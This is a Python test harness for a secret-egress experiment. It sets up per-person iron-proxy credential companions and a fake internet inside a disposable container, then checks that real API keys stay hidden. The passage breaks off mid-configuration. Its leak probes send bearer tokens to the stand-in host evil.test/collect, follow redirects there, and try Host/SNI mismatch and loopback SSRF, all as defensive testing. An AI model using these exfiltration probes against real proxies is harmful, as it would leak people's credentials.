"""Secret-egress companion experiment. Runs as root inside the disposable,
networkless rootless container started by scripts/test-secret-egress.sh;
never on a host. It creates synthetic people and companion UIDs, a fake
internet (fixtures.py), per-person iron-proxy companions and a site-level
holder, then records observations against expectations.

Each check has an expectation. Some expectations are known gaps (expect
"gap"): the check passes when the gap is observed exactly as documented, so a
changed upstream behaviour shows up as a failure to re-read, not as silence.
Output: one JSON line per check, then a final SECRET_EGRESS_RESULT= line."""

import base64
import binascii
import json
import os
import secrets
import shutil
import subprocess
import sys
import time
import urllib.parse

SRC = "/opt/lab/src"
BIN = "/opt/lab/bin"
ROOT = "/lab/root"      # root-only fixture state and logs
PUB = "/lab/pub"        # public certificates
STATE = "/var/lib/oh-secrets"
RUN = "/run/oh-egress"
PY = ["python3", "-I"]

USERS = {"alice": 22001, "bob": 22002, "alice-secrets": 22101, "bob-secrets": 22102,
         "oh-site-secrets": 22200}
PEOPLE = ["alice", "bob"]
FRONT_PORT = {"alice": 18001, "bob": 18002}
HOSTS = [  # name, ip, ports, ca
    ("api.alpha.test", "127.0.0.10", [443, 8443], "public"),
    ("evil.test", "127.0.0.11", [443], "public"),
    ("badtls.test", "127.0.0.12", [443], "untrusted"),
    ("issuer.test", "127.0.0.13", [443], "public"),
    ("graph.test", "127.0.0.14", [443], "public"),
    ("site-api.test", "127.0.0.15", [443], "public"),
    ("reflect.alpha.test", "127.0.0.16", [443], "public"),
    ("unrelated.test", "127.0.0.20", [443], "public"),
]

results = []
procs = {}
# Real values are generated now and never appear in this file.
REAL = {p: "REALKEY-%s-%s" % (p, secrets.token_hex(12)) for p in PEOPLE}
SITE_KEY = "REALSITE-" + secrets.token_hex(12)
SENTINEL = {p: "oh-sentinel-%s-alpha" % p for p in PEOPLE}
SITE_SENTINEL = "oh-sentinel-site"
OAUTH_RT = {"iron-native": "rt-" + secrets.token_hex(16), "adapter": "rt-" + secrets.token_hex(16)}
ACCESS_TTL = 13  # golang.org/x/oauth2 refreshes 10 s before expiry


def check(cid, group, expect, ok, detail):
    rec = {"id": cid, "group": group, "expect": expect, "ok": bool(ok), "detail": detail}
    results.append(rec)
    print(json.dumps(rec), flush=True)


def sh(argv, **kw):
    return subprocess.run(argv, check=True, capture_output=True, text=True, **kw)


def as_user(user, argv, env=None, umask=None, timeout=30, popen=False, stdout=None):
    uid = USERS[user]
    inner = argv
    if umask is not None:
        inner = ["sh", "-c", 'umask %s; exec "$@"' % umask, "sh"] + argv
    cmd = ["setpriv", "--reuid=%d" % uid, "--regid=%d" % uid, "--clear-groups", "--no-new-privs",
           "--inh-caps=-all", "--"] + inner
    base = {"PATH": "/usr/local/bin:/usr/bin:/bin", "HOME": "/home/" + user if user in PEOPLE else "/nonexistent",
            "LANG": "C.UTF-8"}
    base.update(env or {})
    if popen:
        return subprocess.Popen(cmd, env=base, stdout=stdout or subprocess.DEVNULL, stderr=subprocess.STDOUT)
    return subprocess.run(cmd, env=base, capture_output=True, text=True, timeout=timeout)


def probe(user, *args, env=None):
    r = as_user(user, PY + [SRC + "/probe.py"] + list(args), env=env)
    try:
        return json.loads(r.stdout.strip().splitlines()[-1])
    except (IndexError, ValueError):
        return {"ok": False, "error": "probe output", "stdout": r.stdout, "stderr": r.stderr}


def curl(user, url, *extra, env=None, timeout=20):
    # -i keeps response headers; they are returned with stderr so every leak
    # scan sees them too. The body is what follows the last header block.
    r = as_user(user, ["curl", "-sS", "-i", "--max-time", "10", "-o", "-", "-w", "\n%{http_code}"]
                + list(extra) + [url],
                env=env, timeout=timeout)
    out, _, code = r.stdout.rpartition("\n")
    heads, sep, body = out.rpartition("\n\n")  # text mode turns CRLF into LF
    if not sep:
        heads, body = "", out
    return code.strip(), body, r.stderr + heads


def wait_path(p, t=15):
    end = time.time() + t
    while time.time() < end:
        if os.path.exists(p):
            return True
        time.sleep(0.05)
    return False


def encodings(v):
    b = v.encode()
    return {v, base64.b64encode(b).decode(), base64.urlsafe_b64encode(b).decode(),
            base64.b64encode(b"x:" + b).decode(), binascii.hexlify(b).decode(),
            urllib.parse.quote(v, safe=""), v[::-1]}


def leaks_in(text, values):
    return sorted({name for name, v in values.items() for e in encodings(v) if e and e in text})


def fixture_log():
    with open(ROOT + "/fixture.jsonl") as f:
        return [json.loads(line) for line in f if line.strip()]


def received(host, port=443):
    return [r for r in fixture_log() if r["host"] == host and r["port"] == port]


# ---------------------------------------------------------------- setup

def gen_ca(dirp, cn, owner):
    key, crt = dirp + "/ca.key", dirp + "/ca.crt"
    sh(["openssl", "req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes",
        "-keyout", key, "-out", crt, "-days", "2", "-subj", "/CN=" + cn,
        "-addext", "basicConstraints=critical,CA:TRUE", "-addext", "keyUsage=critical,keyCertSign"])
    os.chmod(key, 0o600)
    os.chmod(crt, 0o644)
    if owner:
        os.chown(key, USERS[owner], USERS[owner])
        os.chown(crt, USERS[owner], USERS[owner])
    return key, crt


def gen_leaf(name, ca_key, ca_crt):
    key, csr, crt = ROOT + "/%s.key" % name, ROOT + "/%s.csr" % name, ROOT + "/%s.crt" % name
    ext = ROOT + "/%s.ext" % name
    open(ext, "w").write("subjectAltName=DNS:%s\nextendedKeyUsage=serverAuth\n" % name)
    sh(["openssl", "req", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes", "-keyout", key,
        "-out", csr, "-subj", "/CN=" + name])
    sh(["openssl", "x509", "-req", "-in", csr, "-CA", ca_crt, "-CAkey", ca_key, "-CAcreateserial",
        "-out", crt, "-days", "2", "-extfile", ext])
    return key, crt


def write_owned(path, data, owner, mode=0o600):
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, mode)
    with os.fdopen(fd, "w") as f:
        f.write(data)
    os.chown(path, USERS[owner], USERS[owner])
    os.chmod(path, mode)


def mkdir(path, owner, group, mode):
    os.makedirs(path, exist_ok=True)
    os.chown(path, USERS[owner], USERS[group])
    os.chmod(path, mode)


def setup():
    os.umask(0o022)
    with open("/etc/passwd", "a") as pw, open("/etc/group", "a") as gr:
        for u, uid in USERS.items():
            home = "/home/" + u if u in PEOPLE else "/nonexistent"
            pw.write("%s:x:%d:%d::%s:/usr/sbin/nologin\n" % (u, uid, uid, home))
            gr.write("%s:x:%d:\n" % (u, uid))
    for p in PEOPLE:
        mkdir("/home/" + p, p, p, 0o700)
    with open("/etc/hosts", "a") as h:
        for name, ip, _, _ in HOSTS:
            h.write("%s %s\n" % (ip, name))
    mkdir(ROOT, "alice", "alice", 0o700)  # placeholder owner fixed below
    os.chown(ROOT, 0, 0)
    os.makedirs(PUB, exist_ok=True)
    os.chmod(PUB, 0o755)
    pub_key, pub_crt = gen_ca(ROOT, "lab public CA", None)
    shutil.copy(pub_crt, PUB + "/public-ca.pem")
    os.chmod(PUB + "/public-ca.pem", 0o644)
    unt = ROOT + "/untrusted"
    os.makedirs(unt)
    unt_key, unt_crt = gen_ca(unt, "untrusted CA", None)
    hosts = []
    for name, ip, ports, ca in HOSTS:
        k, c = gen_leaf(name, *(pub_key, pub_crt) if ca == "public" else (unt_key, unt_crt))
        hosts.append({"name": name, "ip": ip, "ports": ports, "cert": c, "key": k})
    cfg = {"hosts": hosts, "log": ROOT + "/fixture.jsonl", "ready": ROOT + "/fixture.ready",
           "api_keys": {REAL[p]: p for p in PEOPLE}, "site_key": SITE_KEY, "oauth_grants": OAUTH_RT,
           "access_ttl": ACCESS_TTL, "issuer_state": ROOT + "/issuer.json", "reseed": ROOT + "/reseed.json",
           "issuer_delay": 0.3, "issued": ROOT + "/issued.jsonl"}
    json.dump(cfg, open(ROOT + "/fixture.json", "w"))
    os.chmod(ROOT + "/fixture.json", 0o600)
    procs["fixture"] = subprocess.Popen(PY + [SRC + "/fixtures.py", ROOT + "/fixture.json"],
                                        stdout=open(ROOT + "/fixture.out", "w"), stderr=subprocess.STDOUT)
    if not wait_path(ROOT + "/fixture.ready"):
        raise SystemExit("fixture did not start: " + open(ROOT + "/fixture.out").read())
    mkdir(STATE, "alice", "alice", 0o755)
    os.chown(STATE, 0, 0)
    mkdir(RUN, "alice", "alice", 0o755)
    os.chown(RUN, 0, 0)
    for p in PEOPLE:
        comp = p + "-secrets"
        d = STATE + "/" + p
        mkdir(d, comp, comp, 0o700)
        mkdir(d + "/private", comp, comp, 0o700)
        mkdir(d + "/oauth", comp, comp, 0o700)
        gen_ca(d, "%s companion CA" % p, comp)
        write_owned(d + "/api-key", REAL[p], comp)
        # setgid directory: the socket iron creates inherits the person's group.
        mkdir(RUN + "/" + p, comp, p, 0o2750)
        shutil.copy(d + "/ca.crt", RUN + "/" + p + "/ca.crt")
        os.chown(RUN + "/" + p + "/ca.crt", USERS[comp], USERS[p])
        os.chmod(RUN + "/" + p + "/ca.crt", 0o640)
    d = STATE + "/site"
    mkdir(d, "oh-site-secrets", "oh-site-secrets", 0o700)
    mkdir(d + "/private", "oh-site-secrets", "oh-site-secrets", 0o700)
    gen_ca(d, "site holder CA", "oh-site-secrets")
    write_owned(d + "/site-key", SITE_KEY, "oh-site-secrets")
    mkdir(RUN + "/site", "oh-site-secrets", "oh-site-secrets", 0o755)
    shutil.copy(d + "/ca.crt", RUN + "/site/ca.crt")
    os.chmod(RUN + "/site/ca.crt", 0o644)
    # Each person's per-process trust bundle: own companion CA, site CA, and
    # the public CA for direct traffic. No system trust store changes.
    for p in PEOPLE:
        bundle = "/home/%s/egress-ca.pem" % p
        with open(bundle, "w") as b:
            for f in (RUN + "/%s/ca.crt" % p, RUN + "/site/ca.crt", PUB + "/public-ca.pem"):
                b.write(open(f).read())
        os.chown(bundle, USERS[p], USERS[p])


# ---------------------------------------------------------------- iron

def rule(host, paths=None, tls=True):
    r = {"host": host, "require_tls": tls}
    if paths:
        r["paths"] = paths
    return r


def with_connect(rules):
    """iron evaluates the allowlist once for the CONNECT (path "") and again
    for every request inside the tunnel, so a path-restricted host needs a
    CONNECT-only rule as well; the inner requests still meet the path rule."""
    extra = [{"host": r["host"], "methods": ["CONNECT"]} for r in rules if r.get("paths")]
    return rules + extra


def iron_config(person, extra_transforms=None, extra_allow=None, secrets_list=None, listeners=None,
                deny=("127.0.0.1/32", "169.254.169.254/32")):
    d = STATE + "/" + person
    allow = [{"host": "api.alpha.test", "paths": ["/v1/*"]}, {"host": "reflect.alpha.test"},
             {"host": "badtls.test"}] + (extra_allow or [])
    sec = secrets_list if secrets_list is not None else [
        {"source": {"type": "file", "path": d + "/api-key"},
         "replace": {"proxy_value": SENTINEL.get(person, ""), "match_headers": ["Authorization"], "require": True},
         "rules": [rule("api.alpha.test", ["/v1/*"])]},
        # Deliberately misconfigured route: a reflecting endpoint is approved.
        {"source": {"type": "file", "path": d + "/api-key"},
         "inject": {"header": "Authorization", "formatter": "Bearer {{ .Value }}", "require": True},
         "rules": [rule("reflect.alpha.test")]},
        {"source": {"type": "file", "path": d + "/api-key"},
         "inject": {"header": "Authorization", "formatter": "Bearer {{ .Value }}", "require": True},
         "rules": [rule("badtls.test")]},
    ]
    lst = listeners or {
        "http_listen": "unix:%s/private/http.sock" % d,
        "https_listen": "unix:%s/private/https.sock" % d,
        "tunnel_listen": "unix:%s/%s/proxy.sock" % (RUN, person),
    }
    cfg = {
        "dns": {"enabled": False},
        "proxy": dict({k: v for k, v in lst.items() if k != "metrics"}, upstream_deny_cidrs=list(deny),
                      max_request_body_bytes=65536),
        "metrics": {"listen": lst.get("metrics", "unix:%s/private/metrics.sock" % d)},
        "tls": {"mode": "mitm", "ca_cert": d + "/ca.crt", "ca_key": d + "/ca.key"},
        "transforms": [{"name": "allowlist", "config": {"rules": with_connect(allow)}},
                       {"name": "secrets", "config": {"secrets": sec}}] + (extra_transforms or []),
        "log": {"level": "info"},
    }
    return cfg


def start_iron(name, owner, cfg, peer_uids, binary="iron-patched", umask="007", sock=None):
    d = STATE + "/" + name.split(":")[0]
    path = d + "/private/%s.json" % name.replace(":", "-")
    write_owned(path, json.dumps(cfg, indent=1), owner)
    log = open(ROOT + "/iron-%s.log" % name.replace(":", "-"), "a")
    env = {"SSL_CERT_FILE": PUB + "/public-ca.pem"}
    if peer_uids:
        env["IRON_PROXY_UNIX_PEER_UIDS"] = ",".join(str(u) for u in peer_uids)
    p = as_user(owner, [BIN + "/" + binary, "-config", path], env=env, umask=umask, popen=True, stdout=log)
    procs["iron:" + name] = p
    if sock and not wait_path(sock, 15):
        raise RuntimeError("iron %s did not start: %s" % (name, open(log.name).read()[-1500:]))
    time.sleep(0.3)
    return p


def stop(name):
    p = procs.pop(name, None)
    if p:
        p.terminate()
        try:
            p.wait(5)
        except subprocess.TimeoutExpired:
            p.kill()
            p.wait()


def person_env(p, via="front"):
    env = {"CURL_CA_BUNDLE": "/home/%s/egress-ca.pem" % p, "ALPHA_API_KEY": SENTINEL[p]}
    if via == "front":
        env["HTTPS_PROXY"] = "http://127.0.0.1:%d" % FRONT_PORT[p]
    return env


def sock(p):
    return "%s/%s/proxy.sock" % (RUN, p)


# ---------------------------------------------------------------- groups

def g0_stock_control():
    """Unpatched iron-proxy can only listen on TCP: any local UID reaches it."""
    lst = {"http_listen": "127.0.0.1:19080", "https_listen": "127.0.0.1:19443",
           "tunnel_listen": "127.0.0.1:19001", "metrics": "127.0.0.1:19090"}
    start_iron("alice:stock", "alice-secrets", iron_config("alice", listeners=lst), None, binary="iron-stock")
    time.sleep(1)
    code, body, err = curl("bob", "https://api.alpha.test/v1/whoami", "-x", "http://127.0.0.1:19001", "-k",
                           "-H", "Authorization: Bearer " + SENTINEL["alice"])
    who = json.loads(body).get("who") if body.startswith("{") else None
    check("0.stock-tcp-listener-crosses-users", 0, "gap", who == "alice",
          {"status": code, "who": who, "note": "bob used alice's stock TCP tunnel listener with alice's (non-secret) sentinel"})
    stop("iron:alice:stock")


def start_companions():
    for p in PEOPLE:
        start_iron(p, p + "-secrets", iron_config(p), [USERS[p]], sock=sock(p))
        routes = ["api.alpha.test:443=" + sock(p), "graph.test:443=" + sock(p),
                  "reflect.alpha.test:443=" + sock(p), "badtls.test:443=" + sock(p),
                  "site-api.test:443=" + RUN + "/site/proxy.sock"]
        procs["front:" + p] = as_user(p, PY + [SRC + "/front.py", "127.0.0.1:%d" % FRONT_PORT[p]] + routes,
                                      popen=True, stdout=open(ROOT + "/front-%s.log" % p, "a"))
    site_cfg = iron_config("site", secrets_list=[
        {"source": {"type": "file", "path": STATE + "/site/site-key"},
         "replace": {"proxy_value": SITE_SENTINEL, "match_headers": ["Authorization"], "require": True},
         "rules": [rule("site-api.test", ["/v1/*"])]}],
        listeners={"http_listen": "unix:%s/site/private/http.sock" % STATE,
                   "https_listen": "unix:%s/site/private/https.sock" % STATE,
                   "tunnel_listen": "unix:%s/site/proxy.sock" % RUN,
                   "metrics": "unix:%s/site/private/metrics.sock" % STATE})
    site_cfg["transforms"][0]["config"]["rules"] = with_connect([{"host": "site-api.test", "paths": ["/v1/*"]}])
    # Socket mode 0666; admission is the kernel-attested peer UID list.
    start_iron("site", "oh-site-secrets", site_cfg, [USERS["alice"]], umask="111", sock=RUN + "/site/proxy.sock")
    time.sleep(0.5)


def g1_boundaries():
    for p in PEOPLE:
        code, body, err = curl(p, "https://api.alpha.test/v1/whoami", "-H", "Authorization: Bearer " + SENTINEL[p],
                               env=person_env(p))
        who = json.loads(body).get("who") if body.startswith("{") else None
        check("1.own-route-works:" + p, 1, "pass", code == "200" and who == p, {"status": code, "who": who, "err": err[-200:]})
        # The explicit Unix-socket client path: curl's SOCKS5-over-Unix proxy.
        code, body, err = curl(p, "https://api.alpha.test/v1/whoami", "-x", "socks5h://localhost" + sock(p),
                               "-H", "Authorization: Bearer " + SENTINEL[p], env=person_env(p, None))
        who = json.loads(body).get("who") if body.startswith("{") else None
        check("1.unix-socket-client-works:" + p, 1, "pass", code == "200" and who == p, {"status": code, "who": who, "err": err[-200:]})
    # A second instance on the same socket path must refuse, not take over.
    dup = start_iron("alice:dup", "alice-secrets", iron_config("alice"), [USERS["alice"]])
    try:
        rc = dup.wait(5)
    except subprocess.TimeoutExpired:
        rc = None
    procs.pop("iron:alice:dup", None)
    code, body, _ = curl("alice", "https://api.alpha.test/v1/whoami", "-H", "Authorization: Bearer " + SENTINEL["alice"],
                         env=person_env("alice"))
    # iron v0.61.0 exits 0 even after a fatal listener error, so the
    # refusal is read from its log rather than its exit status.
    refused = "already in use" in open(ROOT + "/iron-alice-dup.log").read()
    check("1.live-socket-not-taken-over", 1, "pass", rc is not None and refused and code == "200",
          {"duplicate_exit": rc, "duplicate_refused": refused, "original_status": code})
    if rc is None:
        dup.kill()
    a, b = "alice", "bob"
    for path in [STATE + "/bob/api-key", STATE + "/alice/api-key", STATE + "/alice/ca.key",
                 STATE + "/site/site-key", STATE + "/site/ca.key", STATE + "/alice/private/alice.json"]:
        r = probe(a, "read", path)
        check("1.cannot-read:" + path, 1, "pass", r.get("errno") == 13 and os.path.exists(path), r)
    pid = procs["iron:alice"].pid
    # setpriv execs iron in place, so the Popen pid is iron's pid.
    for f in ("environ", "mem", "maps"):
        r = probe(a, "read", "/proc/%d/%s" % (pid, f))
        check("1.cannot-read-companion-proc:" + f, 1, "pass", r.get("errno") == 13 and procs["iron:alice"].poll() is None,
              {k: r.get(k) for k in ("ok", "errno", "error")})
    r = probe(a, "kill", str(pid))
    check("1.cannot-signal-companion", 1, "pass", r.get("errno") == 1 and procs["iron:alice"].poll() is None, r)
    r = probe(a, "unix", sock(b))
    check("1.cannot-connect-other-socket", 1, "pass", r.get("errno") == 13 and os.path.exists(sock(b)), r)
    code, body, err = curl(a, "https://api.alpha.test/v1/whoami", "-x", "http://127.0.0.1:%d" % FRONT_PORT[b],
                           "-H", "Authorization: Bearer " + SENTINEL[b], env=person_env(a, None))
    time.sleep(0.2)
    rejected = "rejected peer uid %d" % USERS[a] in open(ROOT + "/front-bob.log").read()
    check("1.cannot-use-other-front", 1, "pass", code != "200" and rejected,
          {"status": code, "front_logged_rejection": rejected, "err": err[-200:]})
    # Even with the socket's directory and mode opened, the peer-UID filter
    # rejects another person: defence in depth for a permission mistake.
    os.chmod(RUN + "/bob", 0o2755)
    os.chmod(sock(b), 0o777)
    r = probe(a, "unix", sock(b))
    time.sleep(0.2)
    logged = '"peer_uid":%d' % USERS[a] in open(ROOT + "/iron-bob.log").read()
    # ECONNRESET or an empty reply means connect(2) succeeded and the
    # listener then closed it; the listener's own log names the UID.
    check("1.peer-uid-filter-rejects-with-open-perms", 1, "pass",
          (r.get("errno") == 104 or (r.get("connected") and not r.get("reply"))) and logged, dict(r, listener_logged=logged))
    os.chmod(RUN + "/bob", 0o2750)
    os.chmod(sock(b), 0o770)
    # SSRF: alice's companion must not dial bob's front (loopback control).
    r = probe(a, "tunnel", sock(a), "127.0.0.1:%d" % FRONT_PORT[b], "", "127.0.0.1", "/", "x")
    check("1.companion-refuses-loopback-ssrf", 1, "pass", r.get("status") not in ("200",) and "who" not in r.get("body", ""), r)


def g2_leaks():
    a = "alice"
    env = person_env(a)
    before = len(fixture_log())
    probes = {}
    probes["unapproved-host"] = curl(a, "https://evil.test/collect", "-H", "Authorization: Bearer " + SENTINEL[a], env=env)
    probes["unapproved-host-via-companion"] = curl(a, "https://evil.test/collect", "-x", "socks5h://localhost" + sock(a),
                                                   "-H", "Authorization: Bearer " + SENTINEL[a], env=person_env(a, None))
    # The front tunnels unknown ports blind; via the companion socket directly:
    probes["alternate-port-via-companion"] = curl(a, "https://api.alpha.test:8443/v1/whoami", "-x",
                                                  "socks5h://localhost" + sock(a), "-H",
                                                  "Authorization: Bearer " + SENTINEL[a], env=person_env(a, None))
    probes["alternate-port-via-front"] = curl(a, "https://api.alpha.test:8443/v1/whoami", "-H",
                                              "Authorization: Bearer " + SENTINEL[a], env=env)
    probes["echo-path-on-approved-host"] = curl(a, "https://api.alpha.test/echo", "-H", "Authorization: Bearer " + SENTINEL[a], env=env)
    probes["redirect-followed-with-auth"] = curl(a, "https://api.alpha.test/v1/redirect?to=https://evil.test/collect",
                                                 "--location-trusted", "-H", "Authorization: Bearer " + SENTINEL[a], env=env)
    b64 = base64.b64encode(("x:" + SENTINEL[a]).encode()).decode()
    probes["basic-encoded-sentinel"] = curl(a, "https://api.alpha.test/v1/whoami", "-H", "Authorization: Basic " + b64, env=env)
    probes["sentinel-in-query"] = curl(a, "https://api.alpha.test/v1/whoami?key=" + urllib.parse.quote(SENTINEL[a]),
                                       "-H", "Authorization: Bearer " + SENTINEL[a], env=env)
    probes["sentinel-in-other-header"] = curl(a, "https://api.alpha.test/v1/whoami", "-H", "X-Api-Key: " + SENTINEL[a],
                                              "-H", "Authorization: Bearer " + SENTINEL[a], env=env)
    big = "/home/alice/big.bin"
    with open(big, "w") as f:
        f.write(("A" * 70000) + SENTINEL[a])
    os.chown(big, USERS[a], USERS[a])
    probes["oversize-body"] = curl(a, "https://api.alpha.test/v1/upload", "-X", "POST", "--data-binary", "@" + big,
                                   "-H", "Authorization: Bearer " + SENTINEL[a], env=env)
    probes["upstream-tls-failure"] = curl(a, "https://badtls.test/anything", env=env)
    probes["misconfigured-reflecting-route"] = curl(a, "https://reflect.alpha.test/anything", env=env)
    vals = {"alice": REAL["alice"], "bob": REAL["bob"], "site": SITE_KEY}
    for k, (code, body, err) in probes.items():
        leaked = leaks_in(body + err, vals)
        expect = "gap" if k == "misconfigured-reflecting-route" else "pass"
        ok = (bool(leaked) if expect == "gap" else not leaked)
        check("2.agent-sees-no-real-credential:" + k, 2, expect, ok, {"status": code, "leaked_to_agent": leaked,
                                                                     "body": body[:160], "err": err[-160:]})
    # Raw authority confusion through alice's own companion socket.
    raw = {
        "host-header-mismatch": (sock(a), "api.alpha.test:443", "api.alpha.test", "evil.test", "/v1/whoami"),
        "sni-mismatch": (sock(a), "evil.test:443", "api.alpha.test", "api.alpha.test", "/v1/whoami"),
        "connect-ip-literal-host-header": (sock(a), "127.0.0.11:443", "api.alpha.test", "api.alpha.test", "/v1/whoami"),
        "accepted-connect-other-sni": (sock(a), "api.alpha.test:443", "evil.test", "evil.test", "/v1/whoami"),
        # The front checks only the CONNECT authority; iron takes the
        # upstream port from the inner Host header.
        "front-port-in-host-header": ("127.0.0.1:%d" % FRONT_PORT[a], "api.alpha.test:443", "api.alpha.test",
                                      "api.alpha.test:8443", "/v1/whoami"),
    }
    for k, args in raw.items():
        mark = len(fixture_log())
        r = probe(a, "tunnel", *args, "Bearer " + SENTINEL[a])
        check("2.agent-sees-no-real-credential:" + k, 2, "pass", not leaks_in(json.dumps(r), vals),
              dict(r, response=r.get("response", "")[:300]))
        if k == "front-port-in-host-header":
            alt = [x for x in fixture_log()[mark:] if x["port"] == 8443 and leaks_in(json.dumps(x), vals)]
            check("2.front-does-not-bind-upstream-port", 2, "gap", bool(alt),
                  {"note": "CONNECT api.alpha.test:443 through the front, inner Host api.alpha.test:8443",
                   "credential_at_8443": bool(alt), "status": r.get("status")})
    # What did the upstream hosts receive? Real credentials may reach only
    # api.alpha.test:443 /v1/* and the deliberately misconfigured reflector.
    wrong = []
    for rec in fixture_log()[before:]:
        legit = (rec["host"] == "api.alpha.test" and rec["port"] == 443 and rec["path"].startswith("/v1/")) \
            or rec["host"] == "reflect.alpha.test"
        leaked = leaks_in(json.dumps(rec), vals)
        if leaked and not legit:
            wrong.append({"host": rec["host"], "port": rec["port"], "path": rec["path"], "leaked": leaked})
    alt = [w for w in wrong if w["host"] == "api.alpha.test" and w["port"] == 8443]
    other = [w for w in wrong if w not in alt]
    check("2.no-real-credential-at-unapproved-host", 2, "pass", not other, {"wrong_receivers": other})
    check("2.iron-rules-do-not-bind-port", 2, "gap", bool(alt),
          {"note": "iron host rules strip the port; via the companion socket a credential goes to an approved host on any port",
           "receivers": alt})
    badtls = received("badtls.test")
    check("2.no-request-over-failed-upstream-tls", 2, "pass", not badtls and probes["upstream-tls-failure"][0] == "502",
          {"status": probes["upstream-tls-failure"][0], "requests_seen": len(badtls)})
    up = [r for r in received("api.alpha.test") if r["path"] == "/v1/upload"]
    # Header replacement only (match_body is off): the oversize body must
    # arrive intact, sentinel included, and carry no real value anywhere.
    check("2.oversize-body-forwarded-unsubstituted", 2, "pass",
          bool(up) and up[-1]["body_len"] == 70000 + len(SENTINEL[a]) and up[-1]["body_tail"].endswith(SENTINEL[a])
          and not leaks_in(up[-1]["body_head"] + up[-1]["body_tail"], {"alice": REAL["alice"]}),
          {"status": probes["oversize-body"][0], "upstream_body_len": up[-1]["body_len"] if up else None})


def scan_logs():
    """Final scan, after every group: static keys, the initial refresh
    tokens and every refresh and access token the issuer ever issued, in
    companion, front and refresher logs and anywhere in the people's homes."""
    vals = {"alice": REAL["alice"], "bob": REAL["bob"], "site": SITE_KEY}
    vals.update({"oauth-initial-" + k: v for k, v in OAUTH_RT.items()})
    if os.path.exists(ROOT + "/issued.jsonl"):
        for i, line in enumerate(open(ROOT + "/issued.jsonl")):
            rec = json.loads(line)
            vals["refresh-%d" % i] = rec["refresh"]
            vals["access-%d" % i] = rec["access"]
    check("2.oauth-tokens-inventoried", 2, "pass", len(vals) > 6, {"values_scanned": len(vals)})
    found = {}
    for p in PEOPLE:
        for root, _, files in os.walk("/home/" + p):
            for f in files:
                path = os.path.join(root, f)
                hit = leaks_in(open(path, errors="replace").read(), vals)
                if hit:
                    found[path] = hit
    check("2.people-homes-hold-no-credential-after-all-groups", 2, "pass", not found, found)
    hits = {}
    for f in sorted(os.listdir(ROOT)):
        if f.startswith(("iron-", "front-", "refresher")):
            leaked = leaks_in(open(ROOT + "/" + f, errors="replace").read(), vals)
            if leaked:
                hits[f] = leaked
    check("2.companion-and-front-logs-hold-no-real-credential", 2, "pass", not hits, hits)


def g4_clients():
    a = "alice"
    env = person_env(a)
    env.update({"NODE_USE_ENV_PROXY": "1", "NODE_EXTRA_CA_CERTS": "/home/alice/egress-ca.pem"})
    r = as_user(a, ["node", SRC + "/pi_like.mjs"], env=env, timeout=40)
    try:
        out = json.loads(r.stdout.strip().splitlines()[-1])
    except (IndexError, ValueError):
        out = {"stdout": r.stdout, "stderr": r.stderr}
    ok = out.get("api", {}).get("body", {}).get("who") == a and out.get("unrelated", {}).get("status") == 200
    check("4.pi-like-node-through-front", 4, "pass", ok and not leaks_in(json.dumps(out), REAL), out)
    wt = "/home/alice/worktrees/run-1"
    r = as_user(a, PY + [SRC + "/worker.py", wt], env=person_env(a), timeout=40)
    try:
        res = json.loads(r.stdout)
        api = json.loads(res["api"])
    except (ValueError, KeyError):
        res, api = {"stdout": r.stdout, "stderr": r.stderr}, {}
    ok = api.get("who") == a and "unrelated.test" in res.get("direct_unrelated", "") and res.get("sid") != os.getsid(0)
    check("4.taskfleet-like-detached-worker", 4, "pass", ok, {"api": api, "direct": res.get("direct_unrelated", "")[:80]})
    # Unrelated networking is untouched: direct, no proxy variables.
    code, body, err = curl(a, "https://unrelated.test/", "--cacert", PUB + "/public-ca.pem")
    check("4.cli-direct-unrelated-network", 4, "pass", code == "200", {"status": code})
    code, body, err = curl(a, "https://unrelated.test/", env=person_env(a))
    check("4.cli-unrelated-through-front-blind", 4, "pass", code == "200", {"status": code})
    # Nothing secret was copied into the person's home, worktree or env.
    found = {}
    for root, _, files in os.walk("/home/alice"):
        for f in files:
            p = os.path.join(root, f)
            hit = leaks_in(open(p, errors="replace").read(), {"alice": REAL["alice"], "site": SITE_KEY})
            if hit:
                found[p] = hit
    check("4.no-secret-in-home-worktree-or-worker-env", 4, "pass", not found, found)
    store = open("/etc/ssl/certs/ca-certificates.crt").read()
    comp_ca = open(STATE + "/alice/ca.crt").read().strip().splitlines()[1]
    check("4.no-system-trust-change", 4, "pass", comp_ca not in store, {"system_store_has_companion_ca": comp_ca in store})


def g5_site():
    a, b = "alice", "bob"
    code, body, err = curl(a, "https://site-api.test/v1/status", "-H", "Authorization: Bearer " + SITE_SENTINEL, env=person_env(a))
    check("5.site-key-admitted-person", 5, "pass", code == "200", {"status": code, "body": body[:80]})
    code, body, err = curl(b, "https://site-api.test/v1/status", "-H", "Authorization: Bearer " + SITE_SENTINEL, env=person_env(b))
    time.sleep(0.2)
    site_log = open(ROOT + "/iron-site.log").read()
    rejected = '"peer_uid":%d' % USERS[b] in site_log and "unix listener rejected peer" in site_log
    check("5.site-key-refused-unadmitted-person", 5, "pass", code != "200" and rejected,
          {"status": code, "listener_logged_rejection": rejected, "err": err[-120:]})
    r = probe(a, "read", STATE + "/site/site-key")
    check("5.site-key-unreadable-by-admitted-person", 5, "pass", r.get("errno") == 13, r)
    log = open(ROOT + "/iron-site.log").read()
    check("5.site-audit-names-calling-uid", 5, "pass", "uid:%d" % USERS[a] in log, {"has_uid": "uid:%d" % USERS[a] in log})
    # Comparison: one process holding both people's keys behind one socket.
    # Without per-caller route binding in iron, admission is all-or-nothing.
    os.makedirs(STATE + "/shared/private", exist_ok=True)
    for x in (STATE + "/shared", STATE + "/shared/private"):
        os.chown(x, USERS["oh-site-secrets"], USERS["oh-site-secrets"])
        os.chmod(x, 0o700)
    for x in ("ca.key", "ca.crt"):
        shutil.copy(STATE + "/site/" + x, STATE + "/shared/" + x)
        os.chown(STATE + "/shared/" + x, USERS["oh-site-secrets"], USERS["oh-site-secrets"])
    for p in PEOPLE:
        write_owned(STATE + "/shared/key-" + p, REAL[p], "oh-site-secrets")
    mkdir(RUN + "/shared", "oh-site-secrets", "oh-site-secrets", 0o755)
    shared = iron_config("shared", secrets_list=[
        {"source": {"type": "file", "path": STATE + "/shared/key-" + p},
         "replace": {"proxy_value": SENTINEL[p], "match_headers": ["Authorization"], "require": False},
         "rules": [rule("api.alpha.test", ["/v1/*"])]} for p in PEOPLE],
        listeners={"http_listen": "unix:%s/shared/private/http.sock" % STATE,
